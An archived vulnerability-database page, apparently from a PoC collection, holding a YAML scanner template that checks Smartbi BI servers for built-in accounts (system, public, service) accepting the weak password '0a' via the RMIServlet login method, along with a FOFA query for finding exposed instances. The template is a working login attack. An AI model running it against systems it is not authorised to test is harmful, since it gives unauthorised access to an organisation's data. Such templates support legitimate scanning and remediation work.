---
title: 'smartbi-bypass-builtin-user-login: Smartbi Default User Weak Password'
cve: ''
severity: 高危
type: ''
vendor: smartbi
product: Smartbi
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/smartbi-bypass-builtin-user-login.yaml
biupoc_url: https://poc.biu.life/ti/aVWi62p8To3BpYIZ2XOUWwvUtsJzLuerjXEab-fu6gjGNBhlM_lOUewEGs_LWr-nobSV5XHIKfo_mZ1qrd6FU8sqMngUhy6bG6cuGhNMqWvMSe0oBKuG
references:
- https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/vulnerability/smartbi-default-user-weakpass.yaml
- https://s4e.io/tools/smartbi-default-login-scanner
- https://github.com/UltimateSec/ultimaste-nuclei-templates/blob/main/smartbi/smartbi-default-user.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/smartbi/smartbi-default-login.yaml
- https://zhuanlan.zhihu.com/p/656078515
- http://www.ol4three.com/2021/01/18/WEB/Exploit/Smartbi-%E6%BC%8F%E6%B4%9E%E6%80%BB%E7%BB%93/
- https://vulners.com/cnvd/CNVD-2023-64853
---

# smartbi-bypass-builtin-user-login: Smartbi Default User Weak Password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/aVWi62p8To3BpYIZ2XOUWwvUtsJzLuerjXEab-fu6gjGNBhlM_lOUewEGs_LWr-nobSV5XHIKfo_mZ1qrd6FU8sqMngUhy6bG6cuGhNMqWvMSe0oBKuG) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Smartbi
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

FOFA: app="SMARTBI" || body="gcfutil = jsloader.resolve('smartbi.gcf.gcfutil')"

## PoC

```yaml
id: smartbi-bypass-builtin-user-login

info:
  name: Smartbi Default User Weak Password
  author: xpoc
  severity: high
  verified: true
  description: |
    FOFA: app="SMARTBI" || body="gcfutil = jsloader.resolve('smartbi.gcf.gcfutil')"
  solutions: "V7 <= Smartbi <= V10"
  reference:
    - https://stack.chaitin.com/techblog/detail?id=113
  tags: smartbi,weakpass
  created: 2023/06/23

rules:
  r0:
    request:
      method: GET
      path: /smartbi/vision/RMIServlet
    expression: response.status == 200 && response.body.bcontains(b'"retCode":"CLIENT_USER_NOT_LOGIN"')
  r1:
    request:
      method: POST
      path: /smartbi/vision/RMIServlet
      body: |
        className=UserService&methodName=loginFromDB&params=["system","0a"]
    expression: response.status == 200 && response.body.bcontains(b'"result":true') && response.body.bcontains(b'"retCode":0')
    stop_if_match: true
  r2:
    request:
      method: POST
      path: /smartbi/vision/RMIServlet
      body: |
        className=UserService&methodName=loginFromDB&params=["public","0a"]
    expression: response.status == 200 && response.body.bcontains(b'"result":true') && response.body.bcontains(b'"retCode":0')
    stop_if_match: true
  r3:
    request:
      method: POST
      path: /smartbi/vision/RMIServlet
      body: |
        className=UserService&methodName=loginFromDB&params=["service","0a"]
    expression: response.status == 200 && response.body.bcontains(b'"result":true') && response.body.bcontains(b'"retCode":0')
    stop_if_match: true
expression: (r0() && r1()) || (r0() && r2()) || (r0() && r3())
```

独立文件：[`pocs/2025/2025_smartbi-bypass-builtin-user-login-smartbi-default-user-weak-password.yaml`](../../pocs/2025/2025_smartbi-bypass-builtin-user-login-smartbi-default-user-weak-password.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/smartbi-bypass-builtin-user-login.yaml
- https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/vulnerability/smartbi-default-user-weakpass.yaml
- https://s4e.io/tools/smartbi-default-login-scanner
- https://github.com/UltimateSec/ultimaste-nuclei-templates/blob/main/smartbi/smartbi-default-user.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/smartbi/smartbi-default-login.yaml
- https://zhuanlan.zhihu.com/p/656078515
- http://www.ol4three.com/2021/01/18/WEB/Exploit/Smartbi-%E6%BC%8F%E6%B4%9E%E6%80%BB%E7%BB%93/
- https://vulners.com/cnvd/CNVD-2023-64853
